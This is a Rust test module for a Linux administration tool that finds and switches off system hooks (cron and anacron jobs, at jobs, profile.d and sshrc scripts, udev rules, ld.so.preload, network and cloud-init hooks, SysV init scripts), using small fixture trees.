    /// The run-parts name rules, against what run-parts printed on Ubuntu 24.04.
    #[test]
    fn run_parts_name_rules() {
        // what `run-parts --test --lsbsysinit` printed for these names on Ubuntu 24.04
        for ok in ["50-motd-news", "00-header", "motd", "_my.thing-v2", "my.pkg-hook", "a--", "foo.bar-baz"] {
            assert!(run_parts_lsb_name(ok), "{ok} should run");
        }
        for skip in ["99-custom.sh", "50-x.dpkg-old", "A_B-c", "-", ".hidden", "x y", "Upper.Dot"] {
            assert!(!run_parts_lsb_name(skip), "{skip} should be skipped");
        }
        // and plain `run-parts --test`
        assert!(run_parts_name("A_B-c") && run_parts_name("-") && !run_parts_name("hook.sh") && !run_parts_name(""));
    }

    /// anacrontab: environment lines skipped, tabs, @periods (even with a blank after the @), the
    /// period in words, and the toggle.
    #[test]
    fn anacrontab_lines() {
        let t = "SHELL=/bin/sh\nRANDOM_DELAY=45\nSTART_HOURS_RANGE=3-22\n# period delay id command\n1\t5\tcron.daily\trun-parts --report /etc/cron.daily\n@monthly 15 cron.monthly nice run-parts /etc/cron.monthly\n";
        let j = parse_anacrontab(t);
        assert_eq!(j.len(), 2);
        assert_eq!((j[0].period.as_str(), j[0].delay.as_str(), j[0].job_id.as_str(), j[0].command.as_str()), ("1", "5", "cron.daily", "run-parts --report /etc/cron.daily"));
        assert_eq!(j[1].period, "@monthly");
        let odd = parse_anacrontab("@ yearly 20 yearly-job/9f2c run-parts /etc/cron.yearly\n");
        assert_eq!((odd[0].period.as_str(), odd[0].delay.as_str(), odd[0].job_id.as_str()), ("@yearly", "20", "yearly-job/9f2c"));
        assert_eq!(describe_period("@yearly"), "yearly");
        assert_eq!(describe_period("30"), "every 30 days");
        assert!(describe_period("@hourly").contains("does not list"));
        let off = toggle_cron_line(t, &j[1].hash, false).unwrap();
        assert!(off.contains("#ctrlpanel-off# @monthly 15 cron.monthly"));
        assert!(!parse_anacrontab(&off)[1].enabled);
    }

    /// at job file names, and the commands inside an at job's here-document.
    #[test]
    fn at_names_and_commands() {
        assert_eq!(parse_at_name("a0000101b2c3d4"), Some(('a', 1, 0x01b2c3d4)));
        assert_eq!(parse_at_name(".SEQ"), None);
        assert_eq!(parse_at_name(".ctrlpanel-held"), None);
        let job = "#!/bin/sh\n# atrun uid=1000 gid=1000\numask 22\nHOME=/home/alice; export HOME\ncd /home/alice || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n${SHELL:-/bin/sh} << 'marcinDELIMITER4b1c7d2e'\ntouch /tmp/x\nlogger hi\n\nmarcinDELIMITER4b1c7d2e\n";
        assert_eq!(at_commands(job), "touch /tmp/x; logger hi");
    }

    /// Every hook kind on a test tree, with the plan for each switch.
    #[test]
    fn hooks_from_a_tree_and_their_plans() {
        let root = tree(
            "hooks",
            &[
                ("/etc/passwd", "root:x:0:0::/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n"),
                ("/etc/systemd/system-generators/site-gen", "#!/bin/sh\n"),
                ("/usr/local/lib/systemd/system-generators/local-gen", "#!/bin/sh\n"),
                ("/etc/anacrontab", "1 5 cron.daily run-parts --report /etc/cron.daily\n"),
                ("/var/spool/cron/atjobs/a0000101b2c3d4", "#!/bin/sh\n${SHELL:-/bin/sh} << 'marcinDELIMITER1'\ntouch /tmp/at-ran\nmarcinDELIMITER1\n"),
                ("/var/spool/cron/atjobs/.SEQ", "1\n"),
                ("/etc/profile.d/proxy.sh", "export http_proxy=http://proxy:3128\n"),
                ("/etc/profile.d/old.sh.ctrlpanel-off", "echo old\n"),
                ("/etc/profile.d/README", "not a script\n"),
                ("/etc/ssh/sshrc", "logger \"ssh login $USER\"\n"),
                ("/home/alice/.ssh/rc", "echo hi\n"),
                ("/etc/udev/rules.d/99-usb.rules", "ACTION==\"add\", SUBSYSTEM==\"usb\", RUN+=\"/usr/local/bin/usb-hook\"\n"),
                ("/etc/udev/rules.d/70-names.rules", "SUBSYSTEM==\"net\", NAME=\"lan0\"\n"),
                ("/etc/ld.so.preload", "/usr/lib/libfoo.so\n"),
                ("/etc/network/if-up.d/route-fix", "#!/bin/sh\n"),
                ("/var/lib/cloud/scripts/per-boot/hello", "#!/bin/sh\n"),
                ("/etc/init.d/legacy", "#!/bin/sh\n"),
            ],
        );
        for p in ["/etc/systemd/system-generators/site-gen", "/usr/local/lib/systemd/system-generators/local-gen", "/var/spool/cron/atjobs/a0000101b2c3d4", "/etc/network/if-up.d/route-fix", "/var/lib/cloud/scripts/per-boot/hello", "/etc/init.d/legacy"] {
            root.chmod(p, 0o755).unwrap();
        }
        fs::create_dir_all(root.p("/etc/rc2.d")).unwrap();
        std::os::unix::fs::symlink("../init.d/legacy", root.p("/etc/rc2.d/S01legacy")).unwrap();
        let mut v = Vec::new();
        generator_items(&root, &mut v);
        anacron_items(&root, &mut v);
        at_items(&root, &mut v);
        profile_items(&root, Family::Debian, &mut v);
        sshrc_items(&root, &mut v);
        udev_items(&root, &mut v);
        preload_items(&root, &mut v);
        nethook_items(&root, Family::Debian, &mut v);
        cloud_items(&root, &mut v);
        sysv_items(&root, &mut v);
        let get = |id: &str| v.iter().find(|i| i.id == id).unwrap_or_else(|| panic!("{id} missing: {:?}", v.iter().map(|i| &i.id).collect::<Vec<_>>())).clone();
        let plan_for = |it: &Item, en: bool| {
            let mut p = Plan::new("t", "t");
            assert!(hook_plan(&root, it, en, &mut p).unwrap());
            p
        };
        // generators: /etc is chmod, /usr/local/lib is masked from /etc
        let g = get("generator:/etc/systemd/system-generators/site-gen");
        assert!(g.enabled);
        assert_eq!(plan_for(&g, false).steps, vec![Step::Chmod { path: g.path.clone(), mode: 0o644 }]);
        let lg = get("generator:/usr/local/lib/systemd/system-generators/local-gen");
        assert_eq!(argvs(&plan_for(&lg, false)), vec!["mkdir /etc/systemd/system-generators", "ln -s /dev/null /etc/systemd/system-generators/local-gen"]);
        // at: held in a hidden folder of the spool, with the same name
        let a = get("at:/var/spool/cron/atjobs/a0000101b2c3d4");
        assert!(a.enabled && a.name == "touch /tmp/at-ran");
        assert_eq!(plan_for(&a, false).steps[1], Step::Rename { from: "/var/spool/cron/atjobs/a0000101b2c3d4".into(), to: "/var/spool/cron/atjobs/.ctrlpanel-held/a0000101b2c3d4".into() });
        // renamed files: profile.d (both states listed), sshrc, udev with RUN only, preload
        let pr = get("profile:/etc/profile.d/proxy.sh");
        assert_eq!(plan_for(&pr, false).steps, vec![Step::Rename { from: "/etc/profile.d/proxy.sh".into(), to: "/etc/profile.d/proxy.sh.ctrlpanel-off".into() }]);
        let old = get("profile:/etc/profile.d/old.sh");
        assert!(!old.enabled);
        assert_eq!(plan_for(&old, true).steps, vec![Step::Rename { from: "/etc/profile.d/old.sh.ctrlpanel-off".into(), to: "/etc/profile.d/old.sh".into() }]);
        assert!(!v.iter().any(|i| i.id.contains("README")));
        assert!(get("sshrc:/home/alice/.ssh/rc").changeable && get("sshrc:/etc/ssh/sshrc").enabled);
        assert!(v.iter().any(|i| i.id == "udev:/etc/udev/rules.d/99-usb.rules") && !v.iter().any(|i| i.id.contains("70-names")), "only rules that run programs");
        assert_eq!(get("preload").name, "/usr/lib/libfoo.so");
        assert!(v.iter().any(|i| i.kind == ItemKind::Anacron && i.note.contains("cron.* folder")));
        let nh = get("nethook:/etc/network/if-up.d/route-fix");
        assert_eq!(plan_for(&nh, false).steps, vec![Step::Chmod { path: nh.path.clone(), mode: 0o644 }]);
        // no ifup in this tree: switchable, but listed as run by nothing
        assert!(nh.enabled && nh.state == "on, but nothing here runs it" && nh.note.contains("ifupdown isn't installed"));
        assert!(get("cloud:/var/lib/cloud/scripts/per-boot/hello").enabled);
        // no sysv generator in this tree: the linked script is reported as not running
        let s = get("sysv:legacy");
        assert!(!s.enabled && !s.changeable && s.state.contains("doesn't run"));
        let _ = fs::remove_dir_all(&root.0);
    }

    /// Hook folders count as run only where their program is installed: ifup, or Debian's
    /// NetworkManager bridge script, for ifupdown's; NetworkManager; networkd-dispatcher.
    #[test]
    fn network_hooks_need_their_runner() {
        let root = tree("nethookrunner", &[("/etc/network/if-up.d/a", "#!/bin/sh\n"), ("/etc/NetworkManager/dispatcher.d/50-b", "#!/bin/sh\n"), ("/etc/networkd-dispatcher/routable.d/c", "#!/bin/sh\n")]);
        for f in ["/etc/network/if-up.d/a", "/etc/NetworkManager/dispatcher.d/50-b", "/etc/networkd-dispatcher/routable.d/c"] {
            root.chmod(f, 0o755).unwrap();
        }
        let states = |r: &Root| {
            let mut v = Vec::new();
            nethook_items(r, Family::Debian, &mut v);
            v.iter().map(|i| (i.id.rsplit('/').next().unwrap_or("").to_string(), i.state.clone())).collect::<Vec<_>>()
        };
        assert!(states(&root).iter().all(|(_, s)| s == "on, but nothing here runs it"));
        // NetworkManager installed: its own folder runs; Debian's bridge script also runs ifupdown's
        root.write_atomic("/usr/sbin/NetworkManager", b"", 0o755, None).unwrap();
        let st = states(&root);
        assert_eq!(st.iter().find(|(n, _)| n == "50-b").unwrap().1, "on");
        assert_eq!(st.iter().find(|(n, _)| n == "a").unwrap().1, "on, but nothing here runs it");
        root.write_atomic("/etc/NetworkManager/dispatcher.d/01-ifupdown", b"#!/bin/sh\n", 0o755, None).unwrap();
        assert_eq!(states(&root).iter().find(|(n, _)| n == "a").unwrap().1, "on");
        root.write_atomic("/usr/bin/networkd-dispatcher", b"", 0o755, None).unwrap();
        assert_eq!(states(&root).iter().find(|(n, _)| n == "c").unwrap().1, "on");
        let _ = fs::remove_dir_all(&root.0);
    }

    /// RHEL keeps init scripts in /etc/rc.d/init.d with links in /etc/rc.d/rcN.d; on a systemd
    /// without SysV support they're listed as not running, each once even where chkconfig's
    /// /etc/init.d link shows the same directory again.
    #[test]
    fn sysv_scripts_in_rhel_paths() {
        let root = tree("sysvrhelhooks", &[("/etc/rc.d/init.d/oldd", "#!/bin/sh\n"), ("/etc/rc.d/init.d/functions", "# sourced, not run\n"), ("/etc/rc.d/init.d/never", "#!/bin/sh\n")]);
        for f in ["/etc/rc.d/init.d/oldd", "/etc/rc.d/init.d/functions", "/etc/rc.d/init.d/never"] {
            root.chmod(f, 0o755).unwrap();
        }
        fs::create_dir_all(root.p("/etc/rc.d/rc3.d")).unwrap();
        std::os::unix::fs::symlink("../init.d/oldd", root.p("/etc/rc.d/rc3.d/S90oldd")).unwrap();
        std::os::unix::fs::symlink("../init.d/never", root.p("/etc/rc.d/rc3.d/K10never")).unwrap();
        std::os::unix::fs::symlink("rc.d/init.d", root.p("/etc/init.d")).unwrap();
        let mut v = Vec::new();
        sysv_items(&root, &mut v);
        let ids: Vec<&str> = v.iter().map(|i| i.id.as_str()).collect();
        assert_eq!(ids, ["sysv:oldd"]);
        assert_eq!(v[0].path, "/etc/init.d/oldd");
        let _ = fs::remove_dir_all(&root.0);
    }
}
